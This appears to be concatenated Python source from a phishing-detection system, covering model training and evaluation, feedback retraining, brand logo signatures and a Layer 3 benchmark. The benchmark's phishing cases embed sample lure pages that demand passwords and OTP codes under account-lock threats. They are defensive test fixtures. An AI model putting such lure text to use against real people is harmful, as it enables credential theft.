    fpr_l2, tpr_l2, _ = roc_curve(l2_pred_df["y_true"], l2_pred_df["p2_web_ml_oof"])
    auc_l2 = roc_auc_score(l2_pred_df["y_true"], l2_pred_df["p2_web_ml_oof"])
    fpr_s, tpr_s, _ = roc_curve(l2_pred_df["y_true"], l2_pred_df["p_stacking_oof"])
    auc_s = roc_auc_score(l2_pred_df["y_true"], l2_pred_df["p_stacking_oof"])

    axes[0].plot(fpr1, tpr1, color="#2563EB", lw=2.2, label=f"Tầng 1 Unseen-Host (AUC={auc1:.4f})")
    axes[0].plot(fpr_l2, tpr_l2, color="#16A34A", lw=2.2, label=f"Tầng 2 5-Fold OOF (AUC={auc_l2:.4f})")
    axes[0].plot(fpr_s, tpr_s, color="#7C3AED", lw=2.4, linestyle="--", label=f"Stacking 5-Fold OOF (AUC={auc_s:.4f})")
    axes[0].plot([0, 1], [0, 1], "k:", lw=1)
    axes[0].set_title("Đường cong ROC (0% trùng host)", fontweight="bold")
    axes[0].set_xlabel("False Positive Rate")
    axes[0].set_ylabel("True Positive Rate")
    axes[0].legend(loc="lower right", fontsize=8.0)
    axes[0].grid(alpha=0.4)

    cm1 = confusion_matrix(te_host_df["y"], te_host_df["pred"])
    ConfusionMatrixDisplay(cm1, display_labels=["An toàn", "Độc hại"]).plot(ax=axes[1], cmap="Blues", colorbar=False, values_format=",d")
    axes[1].set_title(f"Tầng 1 Unseen-Host\n(n={len(te_host_df):,})", fontweight="bold")

    cm_s = confusion_matrix(l2_pred_df["y_true"], l2_pred_df["pred_stacking"])
    ConfusionMatrixDisplay(cm_s, display_labels=["An toàn", "Độc hại"]).plot(ax=axes[2], cmap="Greens", colorbar=False, values_format=",d")
    axes[2].set_title(f"Stacking 5-Fold Group-OOF\n(n={len(l2_pred_df):,} web sống)", fontweight="bold")
    fig.tight_layout()
    fig.savefig(OUT_DIR / "02_roc_and_cm_unseen_host.png")
    plt.close(fig)

    # Fig 3: 5-Fold ablation on usable pages.
    fig, ax = plt.subplots(figsize=(11.0, 4.8), dpi=160)
    labels = ab_df["Cau_Hinh"].tolist()
    f1s = ab_df["F1_Score"].tolist()
    aucs = ab_df["ROC_AUC"].tolist()
    y_pos = np.arange(len(labels))
    colors = ["#EF4444", "#3B82F6", "#10B981", "#6366F1", "#7C3AED"]
    bars = ax.barh(y_pos, f1s, color=colors[: len(labels)], height=0.55)
    ax.set_yticks(y_pos)
    ax.set_yticklabels(labels, fontsize=8.8)
    ax.invert_yaxis()
    ax.set_xlim(0.0, 1.18)
    ax.set_xlabel(f"F1-Score (Nested 5-Fold Group-OOF trên {len(l2_pred_df):,} mẫu web)")
    ax.set_title("Đánh giá 5-Fold Group-OOF Không Rò Rỉ: Tầng 1 vs Tầng 2 vs Stacking", fontweight="bold")
    ax.grid(axis="x", linestyle=":", alpha=0.55)
    for bar, f1v, aucv in zip(bars, f1s, aucs):
        ax.text(f1v + 0.012, bar.get_y() + bar.get_height() / 2, f"F1={f1v:.4f} | AUC={aucv:.4f}", va="center", fontsize=8.6, fontweight="bold")
    fig.tight_layout()
    fig.savefig(OUT_DIR / "03_zero_leakage_5fold_ablation.png")
    plt.close(fig)

    # Fig 4: Robustness Study (showing exact 0.0000 drop on Protocol Flip & Case/Slash!)
    fig, ax = plt.subplots(figsize=(11.2, 4.6), dpi=160)
    default_short = ["Origin\n(Gốc)", "Protocol\nFlip", "Case &\nSlash", "Lookalike\nMutate", "Benign\nQuery", "Evasion\nQuery"]
    short = default_short[: len(rob_df)]
    x = np.arange(len(short))
    w = 0.35
    b1 = ax.bar(x - w / 2, rob_df["F1_Score"], width=w, color="#2563EB", label="F1-Score")
    b2 = ax.bar(x + w / 2, rob_df["Recall"], width=w, color="#16A34A", label="Recall")
    ax.set_xticks(x)
    ax.set_xticklabels(short, fontsize=9.2)
    ax.set_ylim(0.75, 1.05)
    ax.set_ylabel("Điểm số (0.0 – 1.0)")
    ax.set_title("Kiểm thử Độ bền sau Chuẩn hóa Bất biến Giao thức (Unseen Hosts)", fontweight="bold")
    ax.grid(axis="y", linestyle=":", alpha=0.55)
    ax.legend(loc="lower left")
    for bars in (b1, b2):
        for bar in bars:
            v = bar.get_height()
            ax.text(bar.get_x() + bar.get_width() / 2, v + 0.006, f"{v:.4f}", ha="center", fontsize=8.2, fontweight="bold")
    fig.tight_layout()
    fig.savefig(OUT_DIR / "04_robustness_unseen_host.png")
    plt.close(fig)


def main() -> None:
    t_all = time.perf_counter()
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    MODEL_DIR.mkdir(parents=True, exist_ok=True)

    print("[1/5] Chuẩn hóa Canonical URL & Cách ly 100% mâu thuẫn nhãn + Cô lập Host Tầng 2...")
    df_l1_pool, df_l2, all_known_hosts, audit = load_and_clean_canonical_data()
    print(
        f"      Gốc: {audit['raw_combined_rows']:,} -> Loại bỏ {audit['total_canonical_conflicts_removed']:,} Canonical URL mâu thuẫn -> "
        f"Còn {audit['clean_canonical_urls']:,} URL sạch ({audit['clean_unique_hosts']:,} host; {audit['mixed_label_shared_hosts']:,} host dùng chung)."
    )
    print(
        f"      Cô lập {audit['l1_rows_excluded_for_zero_l2_host_overlap']:,} dòng trùng host Tầng 2 -> "
        f"Kho Tầng 1 cô lập 0% trùng Tầng 2: {audit['l1_isolated_pool_urls']:,} URL."
    )

    print("\n[2/5] Thí nghiệm 1: 5-Fold Random CV vs 5-Fold Host-Disjoint CV (4 thuật toán, Mean ± Std)...")
    exp1_df, split_meta = run_exp1_5fold_random_vs_host(df_l1_pool, sample_n=60_000)
    print(
        f"      Trùng host trung bình: Random 5-Fold = {split_meta['random_mean_host_overlap_pct']}% | "
        f"Host-Disjoint 5-Fold = {split_meta['host_disjoint_mean_host_overlap_pct']}%"
    )
    print(exp1_df[["Che_Do_Chia", "Thuat_Toan", "Acc_Mean_Std", "F1_Mean_Std", "AUC_Mean_Std", "Avg_Train_Sec"]].to_string(index=False))

    print("\n[3/5] Thí nghiệm 2: Tuning siêu tham số (3-Fold Group-CV) + Chọn ngưỡng Val + Train Tầng 1 Bất biến Giao thức...")
    l1_model, te_host_df, tuning_df, l1_overall, per_type_df, err_df, feat_stats = run_exp2_tuning_and_layer1(df_l1_pool, pool_cap=200_000)
    print("      --- Bảng dò siêu tham số (Group-CV nội bộ) ---")
    print(tuning_df[["Cau_Hinh", "GroupCV3_F1", "GroupCV3_Rec", "GroupCV3_AUC", "Avg_Sec"]].to_string(index=False))
    print(
        f"      Tầng 1 Unseen-Host (n={l1_overall['Test_Rows']:,}, {l1_overall['Test_Unique_Hosts']:,} host mới, thr={l1_overall['Tuned_Threshold']}): "
        f"Acc={l1_overall['Accuracy']:.4f} | Prec={l1_overall['Precision']:.4f} | Rec={l1_overall['Recall']:.4f} | "
        f"F1={l1_overall['F1_Score']:.4f} | AUC={l1_overall['ROC_AUC']:.4f} | ECE={l1_overall['ECE']:.4f} | "
        f"95%CI_F1={l1_overall['Bootstrap_95CI']['f1_ci95']}"
    )
    print(per_type_df.to_string(index=False))

    print("\n[4/5] Thí nghiệm 3: Đánh giá Nested 5-Fold Group-OOF trên các trang có HTML...")
    l1_train_hosts = (set(df_l1_pool["host"]) - set(te_host_df["host"])) | set(l1_model.extra_hosts_)
    all_known_hosts.update(l1_model.extra_hosts_)
    df_l2 = df_l2[df_l2.http_status_code.between(200,299) & (df_l2.html_length > 0)].reset_index(drop=True)
    l2_model, meta_model, l2_cv_df, ab_df, l2_pred_df, meta_info = run_exp3_full_5fold_layer2_stacking(l1_model, df_l2, l1_train_hosts)
    print("      --- 5-Fold Group-CV Tầng 2 (0% trùng host giữa các fold) ---")
    print(l2_cv_df[["Thuat_Toan", "GroupCV5_Acc", "GroupCV5_Rec", "GroupCV5_F1", "GroupCV5_AUC"]].to_string(index=False))
    print(f"\n      --- So sánh trên {len(df_l2):,} mẫu có HTML (Nested 5-Fold Group-OOF) ---")
    print(ab_df[["Cau_Hinh", "GroupCV5_F1_Mean_Std", "Accuracy", "Precision", "Recall", "F1_Score", "ROC_AUC", "Brier", "ECE", "FN", "FP"]].to_string(index=False))
    print(f"      Trọng số Meta-Learner: {meta_info['meta_weights']}")
    print(f"      McNemar (Stacking vs L1) : {meta_info['mcnemar_stacking_vs_l1']}")
    print(f"      McNemar (Stacking vs L2) : {meta_info['mcnemar_stacking_vs_l2']}")
    print(f"      McNemar (Stacking vs Avg): {meta_info['mcnemar_stacking_vs_avg']}")

    print("\n[5/5] Thí nghiệm 4 & 5: Robustness (Bất biến giao thức) + Kiểm chứng Live OOD mới tinh (0% trùng host)...")
    rob_df = run_exp4_robustness(l1_model, te_host_df, threshold=l1_overall["Tuned_Threshold"], sample_n=4000)
    print(rob_df[["Kich_Ban", "Accuracy", "Recall", "F1_Score", "Delta_F1", "ROC_AUC"]].to_string(index=False))

    live_df, live_meta = run_exp5_reproducible_live_ood(
        l1_model, l2_model, meta_model, all_known_hosts, threshold=l1_overall["Tuned_Threshold"]
    )
    if not live_df.empty:
        print(
            f"\n      --- Kiểm chứng Live OOD mới tinh (n={live_meta['n_live_ood']}, 0% trùng mọi tập dữ liệu) ---\n"
            f"      Chỉ Tầng 1 : Acc={live_meta['layer1_only_metrics']['Accuracy']:.4f} | F1={live_meta['layer1_only_metrics']['F1_Score']:.4f} | FP={live_meta['layer1_only_metrics']['FP']} | FN={live_meta['layer1_only_metrics']['FN']}\n"
            f"      Hệ thống ({live_meta['n_unverified']} ca chỉ có URL): Acc={live_meta['full_system_metrics']['Accuracy']:.4f} | F1={live_meta['full_system_metrics']['F1_Score']:.4f} | FP={live_meta['full_system_metrics']['FP']} | FN={live_meta['full_system_metrics']['FN']} | 95%CI_F1={live_meta['bootstrap_95ci_full'].get('f1_ci95')}"
        )

    # Lưu toàn bộ CSV/JSON tái lập 100%
    exp1_df.to_csv(OUT_DIR / "random_vs_host_5fold.csv", index=False)
    tuning_df.to_csv(OUT_DIR / "hyperparameter_tuning.csv", index=False)
    per_type_df.to_csv(OUT_DIR / "layer1_per_type.csv", index=False)
    err_df.to_csv(OUT_DIR / "error_analysis.csv", index=False)
    l2_cv_df.to_csv(OUT_DIR / "layer2_group_cv.csv", index=False)
    ab_df.to_csv(OUT_DIR / "layer2_and_stacking_ablation.csv", index=False)
    l2_pred_df.to_csv(OUT_DIR / "l2_5fold_oof_predictions.csv", index=False)
    rob_df.to_csv(OUT_DIR / "robustness_unseen_host.csv", index=False)
    if not live_df.empty:
        live_df.to_csv(OUT_DIR / "live_ood_verified.csv", index=False)
    (OUT_DIR / "feature_stats.json").write_text(json.dumps(feat_stats, ensure_ascii=False, indent=2), encoding="utf-8")

    # Lưu 3 mô hình sạch + ghi tệp chữ ký toàn vẹn SHA-256 (model_manifest.json)
    joblib.dump(l1_model, MODEL_DIR / "phishing_detector.joblib")
    joblib.dump(l2_model, MODEL_DIR / "layer2_detector.joblib")
    joblib.dump(meta_model, MODEL_DIR / "meta_stacker.joblib")
    write_model_manifest(MODEL_DIR, policy_version=POLICY_VERSION)

    generate_clean_charts(exp1_df, te_host_df, ab_df, l2_pred_df, rob_df)

    distribution = []
    for lbl in (0, 1):
        sub_l2 = df_l2[df_l2["y"] == lbl]
        known_age = sub_l2["ssl_age_days"] >= 0
        distribution.append(
            {
                "label": int(lbl),
                "n": int(len(sub_l2)),
                "hosts": int(sub_l2["host"].nunique()),
                "root_domains": int(sub_l2["root_domain"].nunique()) if "root_domain" in sub_l2.columns else int(sub_l2["host"].nunique()),
                "max_rows_host": int(sub_l2["host"].value_counts().iloc[0]) if len(sub_l2) else 0,
                "median_html": int(sub_l2["html_length"].median()) if len(sub_l2) else 0,
                "short_html": int((sub_l2["html_length"] < 1000).sum()),
                "unknown_age": int((~known_age).sum()),
                "young": int(((sub_l2["ssl_age_days"] >= 0) & (sub_l2["ssl_age_days"] <= 30)).sum()),
                "known_age": int(known_age.sum()),
            }
        )
    weak_coefs = l2_model.content_.coef_[0].tolist()
    weak_p2 = l2_model.content_.predict_proba([[0, 0, 0, 0], [1, 1, 1, 1]])[:, 1].tolist()

    summary = {
        "policy_version": POLICY_VERSION,
        "data_audit": audit,
        "random_vs_host_meta": split_meta,
        "layer1_unseen_host_eval": l1_overall,
        "layer2_stacking_meta": meta_info,
        "live_ood_meta": live_meta,
        "distribution": distribution,
        "weak_tls_coefficients": weak_coefs,
        "weak_tls_p2": weak_p2,
        "total_elapsed_sec": round(time.perf_counter() - t_all, 2),
    }
    (OUT_DIR / "summary.json").write_text(json.dumps(summary, ensure_ascii=False, indent=2), encoding="utf-8")
    print(f"\nHOÀN TẤT TOÀN BỘ QUY TRÌNH HUẤN LUYỆN & ĐÁNH GIÁ TRONG {summary['total_elapsed_sec']}s -> {OUT_DIR}")


if __name__ == "__main__":
    main()

#==================================================================================================
# PHẦN 11 — TÁI HUẤN LUYỆN NHANH KÈM PHẢN HỒI ĐÃ DUYỆT & KÝ SHA-256
# Tệp gốc: scripts/retrain_with_feedback.py (155 dòng)
#==================================================================================================
"""Active-learning retraining pipeline: ingest approved feedback, retrain Layer 2 + Meta-Stacker + Layer 3 Fusion, and seal SHA-256 manifest.

Usage:
  - Fast refresh (Layer 2 + Stacker + Layer 3 Fusion + Manifest, ~15s):
      python -B scripts/retrain_with_feedback.py
  - Full retrain (also retrains Layer 1 URLDetector with approved user feedback, ~15m):
      python -B scripts/retrain_with_feedback.py --full
"""
# [đã khai báo ở đầu tệp] from __future__ import annotations

import argparse
import json
from pathlib import Path
import sys
import time

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import joblib
import numpy as np
import pandas as pd

from scripts.curate_layer2_data import inspect_batch, cap_per_root_domain, MAX_ROWS_PER_ROOT
from scripts.train_and_eval import (
    DATA_FEEDBACK,
    DATA_L2,
    MODEL_DIR,
    OUT_DIR,
    main as run_full_train,
    normalize_host,
    normalize_root_domain,
    run_exp3_full_5fold_layer2_stacking,
)
from scripts.train_layer3 import train as train_layer3_fusion
from src.feedback_pipeline import get_approved_user_feedback, write_model_manifest
from src.layer2_inspector import POLICY_VERSION


def ingest_approved_feedback_into_layer2() -> int:
    """Safely inspect newly approved user feedback URLs and append usable HTML rows into layer2_dataset.csv."""
    approved = get_approved_user_feedback(DATA_FEEDBACK)
    if approved.empty:
        return 0
    existing = pd.read_csv(DATA_L2)
    existing_urls = set(existing["url"].astype(str).str.strip())
    todo = [
        (str(r["url"]).strip(), 0 if str(r["sub_type"]).lower() == "benign" else 1)
        for _, r in approved.iterrows()
        if str(r["url"]).strip() not in existing_urls
    ]
    if not todo:
        return 0
    print(f"Inspecting {len(todo)} approved feedback URLs for Layer 2 ingestion...")
    new_rows = inspect_batch(todo, timeout=4.0)
    if not new_rows:
        return 0
    merged = pd.concat([existing, pd.DataFrame(new_rows)], ignore_index=True)
    curated = cap_per_root_domain(merged, max_per_root=MAX_ROWS_PER_ROOT)
    curated.to_csv(DATA_L2, index=False)
    print(f"Ingested {len(new_rows)} usable approved feedback pages into {DATA_L2}")
    return len(new_rows)


def fast_retrain_layer2_and_stacker() -> None:
    t0 = time.perf_counter()
    ingested = ingest_approved_feedback_into_layer2()

    l1_model = joblib.load(MODEL_DIR / "phishing_detector.joblib")
    df_l2_raw = pd.read_csv(DATA_L2)
    df_l2 = cap_per_root_domain(df_l2_raw, max_per_root=MAX_ROWS_PER_ROOT)
    df_l2["host"] = df_l2["url"].map(normalize_host)
    df_l2 = df_l2[df_l2["host"] != ""].reset_index(drop=True)
    df_l2["root_domain"] = df_l2["host"].map(normalize_root_domain)
    df_l2 = df_l2[df_l2["http_status_code"].between(200, 299) & (df_l2["html_length"] > 0)].reset_index(drop=True)

    print(
        f"Retraining Layer 2 & Meta-Stacker on {len(df_l2):,} usable pages "
        f"({df_l2['host'].nunique():,} hosts, {df_l2['root_domain'].nunique():,} root domains, "
        f"y={df_l2['y'].value_counts().to_dict()})..."
    )
    l2_model, meta_model, l2_cv_df, ab_df, l2_pred_df, meta_info = run_exp3_full_5fold_layer2_stacking(
        l1_model, df_l2, l1_train_hosts=set()
    )
    meta_info["n_unique_root_domains"] = int(df_l2["root_domain"].nunique())
    meta_info["max_rows_per_root_domain_cap"] = MAX_ROWS_PER_ROOT
    meta_info["approved_feedback_ingested_l2"] = ingested

    OUT_DIR.mkdir(parents=True, exist_ok=True)
    l2_cv_df.to_csv(OUT_DIR / "layer2_group_cv.csv", index=False)
    ab_df.to_csv(OUT_DIR / "layer2_and_stacking_ablation.csv", index=False)
    l2_pred_df.to_csv(OUT_DIR / "l2_5fold_oof_predictions.csv", index=False)

    joblib.dump(l2_model, MODEL_DIR / "layer2_detector.joblib")
    joblib.dump(meta_model, MODEL_DIR / "meta_stacker.joblib")
    train_layer3_fusion()
    manifest = write_model_manifest(MODEL_DIR, policy_version=POLICY_VERSION)

    # Update summary.json Layer 2 metadata & distribution while preserving L1 & paired benchmark sections
    summary_path = OUT_DIR / "summary.json"
    summary = json.loads(summary_path.read_text(encoding="utf-8")) if summary_path.exists() else {}
    summary["policy_version"] = POLICY_VERSION
    summary["layer2_stacking_meta"] = meta_info
    if "data_audit" in summary:
        summary["data_audit"]["layer2_clean_rows"] = int(len(df_l2_raw))
        summary["data_audit"]["layer2_unique_hosts"] = int(df_l2["host"].nunique())
        summary["data_audit"]["layer2_unique_root_domains"] = int(df_l2["root_domain"].nunique())

    distribution = []
    for lbl in (0, 1):
        sub_l2 = df_l2[df_l2["y"] == lbl]
        known_age = sub_l2["ssl_age_days"] >= 0
        distribution.append(
            {
                "label": int(lbl),
                "n": int(len(sub_l2)),
                "hosts": int(sub_l2["host"].nunique()),
                "root_domains": int(sub_l2["root_domain"].nunique()),
                "max_rows_host": int(sub_l2["host"].value_counts().iloc[0]) if len(sub_l2) else 0,
                "median_html": int(sub_l2["html_length"].median()) if len(sub_l2) else 0,
                "short_html": int((sub_l2["html_length"] < 1000).sum()),
                "unknown_age": int((~known_age).sum()),
                "young": int(((sub_l2["ssl_age_days"] >= 0) & (sub_l2["ssl_age_days"] <= 30)).sum()),
                "known_age": int(known_age.sum()),
            }
        )
    summary["distribution"] = distribution
    summary["weak_tls_coefficients"] = l2_model.content_.coef_[0].tolist()
    summary["weak_tls_p2"] = l2_model.content_.predict_proba([[0, 0, 0, 0], [1, 1, 1, 1]])[:, 1].tolist()
    summary["model_manifest_updated_at"] = manifest["updated_at"]
    summary_path.write_text(json.dumps(summary, indent=2, ensure_ascii=False), encoding="utf-8")

    print("\n--- Layer 2 5-Fold Root-Domain Group-CV ---")
    print(l2_cv_df[["Thuat_Toan", "GroupCV5_Acc", "GroupCV5_Rec", "GroupCV5_F1", "GroupCV5_AUC"]].to_string(index=False))
    print("\n--- Stacking Ablation (Nested 5-Fold Root-Domain Group-OOF) ---")
    print(ab_df[["Cau_Hinh", "Accuracy", "Precision", "Recall", "F1_Score", "ROC_AUC", "FP", "FN"]].to_string(index=False))
    print(f"\nCompleted fast Layer 2 + Stacker + Manifest refresh in {time.perf_counter() - t0:.2f}s")


def main() -> None:
    parser = argparse.ArgumentParser(description="Active-learning retrain pipeline")
    parser.add_argument("--full", action="store_true", help="Also retrain Layer 1 URLDetector from scratch")
    args = parser.parse_args()
    if args.full:
        ingest_approved_feedback_into_layer2()
        run_full_train()
        train_layer3_fusion()
        write_model_manifest(MODEL_DIR, policy_version=POLICY_VERSION)
    else:
        fast_retrain_layer2_and_stacker()


if __name__ == "__main__":
    main()

#==================================================================================================
# PHẦN 12 — HUẤN LUYỆN BỘ HỢP NHẤT TẦNG 3 & MỞ RỘNG THƯ VIỆN LOGO + BENCHMARK TẦNG 3
# Tệp gốc: scripts/train_layer3.py (52 dòng)
#==================================================================================================
"""Fit an experimental stacker on usable pages. Does not overwrite production models."""
import json
from pathlib import Path
import sys

ROOT = Path(__file__).resolve().parents[1]
if not __package__:
    sys.path.insert(0, str(ROOT))

import numpy as np
import pandas as pd
from sklearn.linear_model import LogisticRegression
from sklearn.model_selection import StratifiedGroupKFold, cross_val_predict
from sklearn.metrics import confusion_matrix

from src.evidence_models import root_domain_weights
from src.features import canonicalize_url_for_ml, extract_registered_domain

FEATURES = ["p1_url", "p2_web_ml_oof", "rule_risk"]


def train():
    oof = pd.read_csv(ROOT / "outputs/clean_eval/l2_5fold_oof_predictions.csv")
    raw = pd.read_csv(ROOT / "data/layer2_dataset.csv")
    raw["canon"] = raw.url.map(canonicalize_url_for_ml)
    raw = raw.drop_duplicates("canon", keep="last")
    df = oof.merge(raw, on="url", validate="1:1", how="left")
    if not (df.y == df.y_true).all():
        raise ValueError("Labels disagree. Refresh the OOF dataset before training.")
    df = df[df.http_status_code.between(200, 299) & (df.html_length > 0)].reset_index(drop=True)
    X, y = df[FEATURES].to_numpy(), df.y_true.to_numpy()
    roots = df.normalized_host.map(extract_registered_domain)
    weights = root_domain_weights(df.normalized_host, y)
    model = LogisticRegression(C=2, class_weight={0: 1.0, 1: 2.0}, random_state=42)
    folds = StratifiedGroupKFold(n_splits=5, shuffle=True, random_state=42)
    p = np.zeros(len(y), dtype=float)
    for tr_i, va_i in folds.split(X, y, groups=roots):
        fold_clf = LogisticRegression(C=2, class_weight={0: 1.0, 1: 2.0}, random_state=42)
        fold_clf.fit(X[tr_i], y[tr_i], sample_weight=root_domain_weights(df.normalized_host.iloc[tr_i], y[tr_i]))
        p[va_i] = fold_clf.predict_proba(X[va_i])[:, 1]
    print("Diagnostic only, reusing cached OOF inputs (root-domain weighted). Not an end-to-end evaluation.")
    print("Rows, hosts, root domains:", len(y), df.normalized_host.nunique(), roots.nunique())
    print("TN, FP, FN, TP:", confusion_matrix(y, p >= .47).ravel())
    model.fit(X, y, sample_weight=weights)
    record = dict(features=FEATURES, coefficients=model.coef_[0].tolist(),
                  intercept=float(model.intercept_[0]), rows=len(y),
                  root_domains=int(roots.nunique()))
    (ROOT / "models/layer3_fusion.json").write_text(json.dumps(record, indent=2), encoding="utf-8")


if __name__ == "__main__":
    train()

#==================================================================================================
# PHẦN 13 — THU THẬP CHỮ KÝ HÌNH ẢNH THƯƠNG HIỆU (14 HÃNG)
# Tệp gốc: scripts/build_brand_signatures.py (85 dòng)
#==================================================================================================
"""Build expanded local visual brand signatures for Layer 3 from official public homepages.

Retains existing verified signatures and safely captures logo/layout descriptors for additional
Vietnamese and global high-value target brands using inspect_url_layer2 + visual.snapshot.
"""
# [đã khai báo ở đầu tệp] from __future__ import annotations

import json
from pathlib import Path
import sys

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from src.layer2_inspector import inspect_url_layer2
from src.visual import descriptors, snapshot

REF_PATH = ROOT / "models/brand_signatures.json"

BRAND_TARGETS: dict[str, str] = {
    "vietcombank": "https://www.vietcombank.com.vn/",
    "bidv": "https://bidv.com.vn/",
    "techcombank": "https://techcombank.com/",
    "mbbank": "https://www.mbbank.com.vn/",
    "vietinbank": "https://www.vietinbank.vn/",
    "acb": "https://acb.com.vn/",
    "vpbank": "https://www.vpbank.com.vn/",
    "momo": "https://momo.vn/",
    "zalopay": "https://zalopay.vn/",
    "vnpay": "https://vnpay.vn/",
    "google": "https://www.google.com/",
    "github": "https://github.com/",
    "python": "https://www.python.org/",
    "microsoft": "https://www.microsoft.com/",
    "apple": "https://www.apple.com/",
    "paypal": "https://www.paypal.com/",
    "wikipedia": "https://www.wikipedia.org/",
    "pypi": "https://pypi.org/",
}


def build_signatures(overwrite_existing: bool = False) -> dict:
    existing = json.loads(REF_PATH.read_text(encoding="utf-8")) if REF_PATH.exists() else {}
    updated = dict(existing)

    for brand, url in BRAND_TARGETS.items():
        if brand in existing and not overwrite_existing:
            print(f"[KEEP] {brand} (already present with {len(existing[brand].get('logos', []))} logos)")
            continue
        rep = inspect_url_layer2(url, timeout=6.0, ml_model=None, capture_html=True)
        if not rep.has_web_data or not rep.snapshot_html:
            print(f"[SKIP] {brand} ({url}): {rep.fetch_error or 'no HTML'}")
            continue
        try:
            view = snapshot(rep.final_url or rep.url, rep.snapshot_html, fetch_assets=True)
            logos, layout = descriptors(view)
            # Keep up to 3 distinct logo descriptors
            seen = set()
            picked = []
            for item in logos:
                if item["shape"] not in seen:
                    seen.add(item["shape"])
                    picked.append({"shape": item["shape"], "ratio": item["ratio"]})
                if len(picked) >= 3:
                    break
            if not picked and not layout:
                print(f"[SKIP] {brand}: no visual descriptors extracted")
                continue
            updated[brand] = {
                "url": rep.final_url or url,
                "logos": picked,
                "layout": layout,
            }
            print(f"[ADD ] {brand}: {len(picked)} logos, layout={'yes' if layout else 'no'}")
        except Exception as exc:
            print(f"[ERR ] {brand}: {type(exc).__name__}: {exc}")

    REF_PATH.write_text(json.dumps(updated, indent=2, ensure_ascii=False), encoding="utf-8")
    print(f"\nSaved {len(updated)} brand signatures -> {REF_PATH}")
    return updated


if __name__ == "__main__":
    build_signatures(overwrite_existing=False)

#==================================================================================================
# PHẦN 14 — BENCHMARK ĐỊNH LƯỢNG CHẾ ĐỘ TỰ ĐỘNG TẦNG 3
# Tệp gốc: scripts/eval_layer3_benchmark.py (255 dòng)
#==================================================================================================
"""Quantitative offline benchmark for Layer 3 (Auto Mode: Layer 1+2+3 vs Base Layer 1+2).

Evaluates real Playwright Chromium rendering + MiniLM ONNX semantic intent + Visual matching
across diverse benign and phishing scenarios (including JS Prototype Pollution, delayed DOM
injection > 550ms, obfuscated text password fields, safety-guidance pages, and official logins).

Outputs:
  - outputs/clean_eval/layer3_benchmark.csv
  - outputs/clean_eval/layer3_benchmark.json
"""
# [đã khai báo ở đầu tệp] from __future__ import annotations

from dataclasses import dataclass
import json
from pathlib import Path
import sys
import time

ROOT = Path(__file__).resolve().parents[1]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import joblib
import numpy as np
import pandas as pd
from sklearn.metrics import accuracy_score, confusion_matrix, f1_score, precision_score, recall_score

from src import layer2_inspector as web
from src.decision import decide
from src.feedback_pipeline import safe_load_joblib

OUT_DIR = ROOT / "outputs/clean_eval"


@dataclass
class Case:
    case_id: str
    category: str
    y_true: int
    url: str
    html: str
    ssl_valid: bool | None = True
    ssl_age_days: int | None = 120
    final_url: str = ""


def build_cases() -> list[Case]:
    return [
        # --- BENIGN CASES (y=0) ---
        Case("B01", "benign_portal", 0, "https://docs.python.org/3/",
             "<title>Python Documentation</title><h1>Welcome to Python 3 docs</h1><p>Read the tutorial and library reference.</p>"),
        Case("B02", "benign_safety_vn", 0, "https://www.vietcombank.com.vn/canh-bao",
             "<title>Vietcombank cảnh báo lừa đảo</title><p>Cảnh báo chiêu trò lừa đảo yêu cầu nhập mã OTP để tránh bị khóa tài khoản. Tuyệt đối không cung cấp mật khẩu hay OTP cho bất kỳ ai.</p>"),
        Case("B03", "benign_safety_en", 0, "https://security.example.org/phishing-guide",
             "<title>How to spot scams</title><p>Never share your password or one-time code with anyone. Scammers ask you to enter your password to avoid suspension.</p>"),
        Case("B04", "benign_login_same_origin", 0, "https://accounts.example.org/login",
             "<title>Sign in</title><form action='/session' method='post'><label>Email</label><input name='email'><label>Password</label><input type='password' name='pass'><button>Sign in</button></form><p>Sign in to your account. Forgot your password?</p>"),
        Case("B05", "benign_login_vn_guidance", 0, "https://portal.hust.edu.vn/dang-nhap",
             "<title>Cổng thông tin sinh viên</title><form action='/auth'><input name='user'><input type='password' name='pw'></form><p>Khi đăng nhập, nhập mã OTP và nếu sai 5 lần tài khoản sẽ bị khóa tạm thời.</p>"),
        Case("B06", "benign_news_bank", 0, "https://vnexpress.net/vietcombank-tang-lai-suat",
             "<title>Vietcombank tăng lãi suất tiền gửi kỳ hạn 12 tháng</title><article><p>Ngân hàng công bố biểu lãi suất mới áp dụng từ tuần này cho khách hàng cá nhân.</p></article>"),
        Case("B07", "benign_ecommerce_purchase", 0, "https://shop.example.org/purchase/checkout",
             "<title>Purchase Guide - Order Summary</title><p>Review your shopping cart and delivery address before completing your order.</p>"),
        Case("B08", "benign_minimal_blog", 0, "https://notes.danluu.example.org/perf",
             "<title>Performance Notes</title><p>A short technical essay on latency distributions, caching, and measurement error.</p>"),
        Case("B09", "benign_faq_account", 0, "https://help.example.org/account-security",
             "<title>Account Security FAQ</title><p>Learn how to protect your account, enable two-factor authentication, and reset forgotten credentials safely.</p>"),
        Case("B10", "benign_form_search", 0, "https://library.example.org/catalog",
             "<title>Digital Library</title><form action='/search'><input name='q' placeholder='Search books'><button>Search</button></form><p>Browse open access academic papers.</p>"),
        Case("B11", "benign_gov_info", 0, "https://dichvucong.example.gov.vn/huong-dan",
             "<title>Hướng dẫn thủ tục hành chính</title><p>Hướng dẫn bảo vệ tài khoản, đổi mật khẩu định kỳ và phòng chống lừa đảo trực tuyến.</p>"),
        Case("B12", "benign_spa_gtm", 0, "https://app.example.org/dashboard",
             "<title>Analytics Workspace</title><iframe src='https://www.googletagmanager.com/ns.html' width='0' height='0'></iframe><style>.hidden{display:none}.a{display:none}.b{display:none}.c{display:none}.d{display:none}.e{display:none}</style><p>Monthly metrics and team reports.</p>"),

        # --- PHISHING / MALICIOUS CASES (y=1) ---
        Case("P01", "phish_urgent_otp_vn", 1, "https://portal-update.example.net/verify",
             "<title>Thông báo tài khoản</title><p>Tài khoản của bạn sẽ bị khóa vĩnh viễn. Yêu cầu nhập mật khẩu và mã OTP ngay lập tức để xác minh danh tính.</p><form action='/collect'><input name='otp' placeholder='Mã xác thực OTP'><input type='password' name='pw'></form>",
             ssl_age_days=2),
        Case("P02", "phish_urgent_en", 1, "https://member-notice.example.net/check",
             "<title>Account Notice</title><p>Your account is suspended. Please verify your account immediately and enter your password and verification code to unlock your account.</p><form action='/post'><input type='password' name='pw'></form>",
             ssl_age_days=3),
